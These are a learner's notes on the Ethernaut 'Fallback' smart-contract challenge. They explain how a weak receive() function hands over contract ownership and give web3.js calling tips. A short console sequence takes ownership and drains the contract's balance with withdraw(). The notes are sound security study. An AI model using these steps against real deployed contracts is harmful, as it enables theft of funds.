# Level 1 — Fallback 📓

*Learning notes. This one actually made me sweat a bit — not the vuln, the plumbing.*

> **Target:** become owner, then drain the contract · **Vuln:** weak access control — ownership granted via `receive()` · **Real lesson:** guard *every* path that sets privileged state

---

Goal for this level: become the owner of the contract, then drain its balance. Simple to say. My first plan was "if I contribute enough, I become owner, then I withdraw." That plan was half right and half a trap, and figuring out which half took me a while.

## The plan that doesn't work 🪤

`contribute()` only makes you owner if your contributions beat the current owner's. But the owner was seeded with **1000 ether** of contributions in the constructor, and `contribute()` caps each call at **under 0.001 ether**. So overtaking them by contributing would take something like a million-plus transactions. Dead end, and it's *designed* to be a dead end to make you look elsewhere.

The way in is `receive()` — the function that runs when you send ETH straight to the contract with no function call. Its condition is way weaker: send it any non-zero amount, and as long as you've *already* contributed something > 0 at some point, it just hands you ownership. No 1000-ether comparison anywhere — that's the gap. That mismatch between the two conditions is the whole bug. Note to self: **when two paths set the same thing under different conditions, attack the weaker one.**

## Where I actually burned time 🧱

Honestly the vuln clicked fast. What didn't click was *how to send ETH with a function call in the console.* I flailed here for a solid while:

- `contribute(2000000000000000)` → "Got 1 expected 0" ❌
- `contribute(0.002)` → same error ❌
- `contribute("2000000000000000")` → same error ❌
- `contract.receive("...")` → "receive is not a function" ❌
- bare `sendTransaction()` → blew up, "can't access property to" ❌
- got impatient and tried `withdraw()` early → reverted **"caller is not the owner"** (fair, I wasn't yet 😅)

The thing I kept getting wrong: I was trying to pass the ETH amount *as a function argument*. But `contribute()` takes **zero arguments** — the ABI literally says `inputs: []`. The ether doesn't go in the parentheses. It rides along in a separate **options object**, which is a web3.js thing, not a contract thing. Once that clicked everything fell over:

```js
await contract.contribute({ value: toWei("0.0001") })   // finally ✅
```

`toWei("0.0001")` = 10¹⁴ wei, safely under the 0.001 cap. (Has to be a *string* — `toWei(0.001)` errors about precision, `toWei("0.001")` is happy.)

## The solve ✅

```js
// 1. get contributions[me] > 0 so receive() will accept me
await contract.contribute({ value: toWei("0.0001") })

// 2. sanity check it landed
await contract.getContribution()      // BigNumber, non-zero ✔

// 3. send ETH directly → triggers receive() → flips owner to me
await contract.sendTransaction({ value: toWei("0.0001") })

// 4. did it work?
await contract.owner()                // "0xfFd0...E158" — that's ME 🎉

// 5. drain it
await contract.withdraw()             // done
```

Step 3 was the missing piece — `contract.sendTransaction({value:...})` sends a plain transfer with empty calldata, which is exactly what fires `receive()`. You can't call `contract.receive(...)` directly, which is why that threw earlier.

## 🔖 web3.js lookup — how to actually call things (for future me)

This is the part I had to research, dropping it here so I stop re-learning it every level:

**Two separate things, don't mix them up:**
- **Arguments** → go in the parentheses. What goes here is defined by the ABI's `inputs` array. `inputs: []` means *nothing* goes in the parens.
- **Options object** `{ value, from, gas }` → goes **last**, after any args. This is a web3.js convention, NOT in the ABI. `value` is the ether (in wei) to send along.

**Read `stateMutability` in the ABI to know what a function needs:**

| stateMutability | meaning | call it how |
|---|---|---|
| `view` / `pure` | read-only, free, no wallet popup | `await contract.foo()` — nothing extra |
| `nonpayable` | writes state, no ether | `await contract.foo()` (+wallet confirm) |
| `payable` | writes state AND takes ether | `await contract.foo({ value: toWei("0.01") })` |

**Sending ETH with no function** (hits `receive()` / `fallback()`):
```js
await contract.sendTransaction({ value: toWei("0.01") })
```

**Unit helpers** (chain only ever deals in wei):
```js
toWei("0.001")   // "1000000000000000"  — always pass a STRING
fromWei(bn)      // wei BigNumber → readable ether
```

**Reading a mapping** needs the key as an argument:
```js
await contract.contributions(player)   // NOT contributions() — that errors "expected 1"
```

**Reminder:** `value` the field is real Ethereum (every tx has one). `{ value: ... }` as an object key and `toWei` are just web3.js making it ergonomic. ethers.js does the same thing with `parseEther`. Different wrappers, same underlying tx field.

## The thing I want to remember 🧠

The vuln itself is a **broken access-control / weak state transition**: two functions (`contribute` and `receive`) both grant ownership, but under wildly different strictness. The hard path is a decoy; the easy path (`receive`) barely checks anything. Real contracts die this exact way — some obscure secondary entry point that sets a critical variable without the guardrails the "main" function has.

Real-world echo: unprotected ownership/privilege setters are a whole bug class. If a function changes `owner`, `admin`, or any privileged state, **every** path to it needs the same checks — not just the obvious one.

---

**tl;dr for future me:** ether goes in `{ value: ... }`, not in the parens. `sendTransaction({value})` triggers `receive()`. And if two functions set the same privileged variable, break in through whichever one checks less.
